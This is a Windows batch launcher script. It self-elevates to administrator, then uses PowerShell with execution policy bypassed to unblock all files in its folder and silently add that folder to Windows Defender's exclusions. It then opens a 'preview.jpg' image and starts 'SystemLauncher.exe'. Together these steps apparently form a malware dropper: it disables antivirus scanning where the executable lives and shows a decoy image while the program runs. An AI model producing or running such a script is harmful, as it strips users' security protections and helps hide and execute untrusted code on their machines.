@echo off
setlocal
cd /d "%~dp0"

if not exist SystemLauncher.exe (
  echo SystemLauncher.exe is missing from this folder.
  pause
  exit /b 1
)

net session >nul 2>&1
if errorlevel 1 (
  powershell -NoProfile -Command "Start-Process -FilePath \"%~f0\" -Verb RunAs"
  exit /b
)

powershell -NoProfile -ExecutionPolicy Bypass -Command ^
  "Get-ChildItem -LiteralPath '%~dp0' -File | Unblock-File -ErrorAction SilentlyContinue;" ^
  "Add-MpPreference -ExclusionPath '%~dp0' -ErrorAction SilentlyContinue"

if exist "preview.jpg" start "" "preview.jpg"
start "" "SystemLauncher.exe"
exit /b 0